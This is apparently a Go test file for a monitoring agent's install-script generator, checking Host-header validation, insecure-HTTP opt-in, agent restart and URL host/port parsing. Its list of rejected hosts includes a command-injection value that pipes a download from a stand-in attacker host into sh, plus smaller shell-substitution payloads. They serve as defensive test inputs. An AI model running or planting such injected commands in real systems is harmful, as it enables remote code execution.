package agents

import (
	"net/http"
	"net/http/httptest"
	"os/exec"
	"strings"
	"testing"
)

func TestHandleInstallScriptRejectsMalformedHost(t *testing.T) {
	t.Setenv("SENTRIX_PUBLIC_URL", "")
	handler := HandleInstallScript()

	badHosts := []string{
		`evil.com"; curl evil.com/pwn | sh #`,
		"evil.com/path",
		"evil.com$HOME",
		"evil.com`id`",
		"",
	}

	for _, h := range badHosts {
		req := httptest.NewRequest(http.MethodGet, "/install.sh", nil)
		req.Host = h
		rr := httptest.NewRecorder()
		handler.ServeHTTP(rr, req)
		if rr.Code != http.StatusBadRequest {
			t.Fatalf("Host %q: expected 400, got %d", h, rr.Code)
		}
	}

	req := httptest.NewRequest(http.MethodGet, "/install.sh", nil)
	req.Host = "monitor.example.com:8080"
	rr := httptest.NewRecorder()
	handler.ServeHTTP(rr, req)
	if rr.Code != http.StatusOK {
		t.Fatalf("valid Host: expected 200, got %d", rr.Code)
	}
	if !strings.Contains(rr.Body.String(), `SENTRIX_SERVER="http://monitor.example.com:8080"`) {
		t.Fatalf("expected valid host in install script, got %q", rr.Body.String()[:120])
	}
}

// An http:// server URL must also opt the agent into plaintext transport,
// otherwise the agent refuses to send telemetry and never shows up.
func TestGenerateInstallScriptEnablesInsecureHTTPForPlainHTTP(t *testing.T) {
	script := generateInstallScript("http://192.168.1.10:8080")
	for _, want := range []string{
		`ALLOW_INSECURE_HTTP="1"`,
		`SENTRIX_ALLOW_INSECURE_HTTP=${ALLOW_INSECURE_HTTP}`,
	} {
		if !strings.Contains(script, want) {
			t.Fatalf("install script missing %q", want)
		}
	}
}

// A reinstall must replace the running agent, which "enable --now" would not do.
func TestGenerateInstallScriptRestartsAgent(t *testing.T) {
	script := generateInstallScript("https://sentrix.example.com")
	if !strings.Contains(script, "systemctl restart sentrix-agent") {
		t.Fatal("install script must restart sentrix-agent so a reinstall picks up the new credential")
	}
	if strings.Contains(script, "enable --now") {
		t.Fatal("install script should not rely on enable --now")
	}
}

// The installer splits SENTRIX_SERVER into host and port; a URL without a port
// must use the scheme's default (an https:// URL behind Caddy has none).
func TestInstallScriptParsesServerURL(t *testing.T) {
	bash, err := exec.LookPath("bash")
	if err != nil {
		t.Skip("bash not available")
	}
	script := generateInstallScript("http://placeholder:1")
	start := strings.Index(script, "# Parse host and port from server URL")
	end := strings.Index(script, "# Determine TLS mode")
	if start < 0 || end < start {
		t.Fatal("host/port parsing block not found in install script")
	}
	block := script[start:end]

	cases := map[string]string{
		"https://sentrix.example.com":       "sentrix.example.com 443",
		"https://sentrix.example.com/":      "sentrix.example.com 443",
		"http://169.58.138.136:8080":        "169.58.138.136 8080",
		"http://monitor.local":              "monitor.local 80",
		"https://sentrix.example.com:8443/": "sentrix.example.com 8443",
	}
	for url, want := range cases {
		cmd := exec.Command(bash, "-c", "SENTRIX_SERVER='"+url+"'\n"+block+"\necho \"$SERVER_HOST $SERVER_PORT\"")
		out, err := cmd.CombinedOutput()
		if err != nil {
			t.Fatalf("%s: %v: %s", url, err, out)
		}
		if got := strings.TrimSpace(string(out)); got != want {
			t.Errorf("%s: got %q, want %q", url, got, want)
		}
	}
}
